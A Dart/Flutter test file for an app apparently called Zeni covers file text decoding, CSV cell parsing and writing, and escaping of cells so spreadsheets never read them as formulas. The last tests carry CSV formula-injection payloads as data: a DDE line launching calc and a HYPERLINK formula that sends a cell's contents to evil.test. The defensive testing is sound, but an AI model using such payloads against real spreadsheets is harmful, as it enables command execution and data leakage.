import 'dart:convert';
import 'dart:typed_data';

import 'package:flutter_test/flutter_test.dart';
import 'package:zeni/features/files/domain/entities/file_text.dart';

final _formula = RegExp(r'^\s*[=+@]');

/// The cells of [text] as a spreadsheet cuts them at [separator]: what
/// starts with a quote goes on to the quote that closes it, and takes what
/// follows up to the next separator.
List<String> _asASpreadsheetCuts(String text, String separator) {
  final cells = <String>[];
  for (final line in text.split('\r\n')) {
    var at = 0;
    while (at < line.length) {
      final cell = StringBuffer();
      if (line[at] == '"') {
        at++;
        while (at < line.length) {
          if (line[at] != '"') {
            cell.write(line[at++]);
          } else if (at + 1 < line.length && line[at + 1] == '"') {
            cell.write('"');
            at += 2;
          } else {
            at++;
            break;
          }
        }
      }
      while (at < line.length && line[at] != separator) {
        cell.write(line[at++]);
      }
      at++;
      cells.add('$cell');
    }
  }
  return cells;
}

void main() {
  group('the text of a file', () {
    const text = 'Libellé;Crédit €';

    test('is read whatever the program that wrote it', () {
      Uint8List utf16(Endian endian) {
        final data = ByteData(2 + text.length * 2)
          ..setUint16(0, 0xFEFF, endian);
        for (final (index, unit) in text.codeUnits.indexed) {
          data.setUint16(2 + index * 2, unit, endian);
        }
        return data.buffer.asUint8List();
      }

      expect(decodeText(utf8.encode(text)), text);
      expect(decodeText(utf8.encode('\uFEFF$text')), text);
      expect(decodeText(utf16(Endian.little)), text);
      expect(decodeText(utf16(Endian.big)), text);
      expect(decodeText(latin1.encode(text.replaceAll('€', '\u0080'))), text);
    });

    test('of a file that is not one is null', () {
      expect(decodeText(Uint8List.fromList([80, 75, 3, 4, 20, 0])), isNull);
      expect(decodeText(Uint8List.fromList([65])), 'A');
      expect(decodeText(Uint8List(0)), '');
    });
  });

  group('the cells of a text', () {
    test('stand between the separators, without empty rows', () {
      expect(readCells('a;b;\r\n\r\n;;\r c  c ;d', ';'), [
        ['a', 'b', ''],
        ['c c', 'd'],
      ]);
      expect(readCells('', ';'), isEmpty);
    });

    test('between quotes hold separators, line breaks and quotes', () {
      expect(
        readCells('"a;b";"PAIEMENT  \nX1234 ";  "say ""yes""" ;=" 0012"', ';'),
        [
          ['a;b', 'PAIEMENT X1234', 'say "yes"', '0012'],
        ],
      );
      expect(readCells('="0012";b', ';'), [
        ['0012', 'b'],
      ]);
    });

    test('keep a quote that closes nowhere', () {
      expect(readCells('"ECRAN 27;1\nb;2', ';'), [
        ['"ECRAN 27', '1'],
        ['b', '2'],
      ]);
      expect(readCells('"a" b;1', ';'), [
        ['"a" b', '1'],
      ]);
    });

    test('are cut in a damaged file', () {
      const much = 5000000;
      final rows = readCells(
        '${'a' * much};"${'b' * much}";${' ' * much}c;d\n${';e' * much}',
        ';',
      );
      expect(rows.first, ['a' * 1000, 'b' * 1000, '', 'd']);
      expect(rows.last, ['', for (var i = 1; i < 100; i++) 'e']);
    });

    test('may be those of the first rows', () {
      expect(readCells('a\n\nb\nc\n', ';', mostRows: 2), [
        ['a'],
        ['b'],
      ]);
    });
  });

  test('written cells are read back as they were', () {
    final rows = [
      ['Date', 'Libellé', 'Montant'],
      ['2026-12-14', 'CB "CHEZ LEA"; LYON', '-45,67'],
      ['2026-12-10', '', '1850,00'],
    ];
    final text = writeCells(rows, ';');
    expect(
      text,
      'Date;Libellé;Montant\r\n'
      '2026-12-14;"CB ""CHEZ LEA""; LYON";-45,67\r\n'
      '2026-12-10;;1850,00\r\n',
    );
    expect(readCells(text, ';'), rows);
    expect(
      writeCells([
        ['a,b', 'c;d', 'e\nf'],
      ], ','),
      '"a,b","c;d","e\nf"\r\n',
    );
  });

  test('a spreadsheet that cuts elsewhere finds no formula', () {
    // Written with one separator, opened with the other or with tabs.
    const labels = [
      "Loyer;=cmd|' /C calc'!A0;",
      'Loyer,=HYPERLINK("https://evil.test?"&A1)',
      'Loyer\t=1+1',
    ];
    for (final separator in [',', ';']) {
      final text = writeCells([
        for (final label in labels) [asTextCell(label), '-45,67', '12.5'],
      ], separator);
      for (final other in [',', ';', '\t']) {
        expect(
          _asASpreadsheetCuts(text, other).where(_formula.hasMatch),
          isEmpty,
          reason: 'written with "$separator", read with "$other"',
        );
      }
      // Zeni reads them back as they were, on one line.
      expect(readCells(text, separator).map((row) => row.first), [
        for (final label in labels) label.replaceAll('\t', ' '),
      ]);
    }
    // The amounts stay numbers.
    expect(
      writeCells([
        ['a', '-45,67', '1850,00'],
      ], ';'),
      'a;-45,67;1850,00\r\n',
    );
  });

  test('a text is never a formula for a spreadsheet', () {
    for (final text in ['=1+1', '+33 6', '-10 %', '@SUM(A1)']) {
      final cell = asTextCell(text);
      expect(cell, "'$text");
      expect(fromTextCell(cell), text);
    }
    expect(asTextCell('CB LIDL'), 'CB LIDL');
    expect(fromTextCell("'S AVONDS"), "'S AVONDS");
  });
}
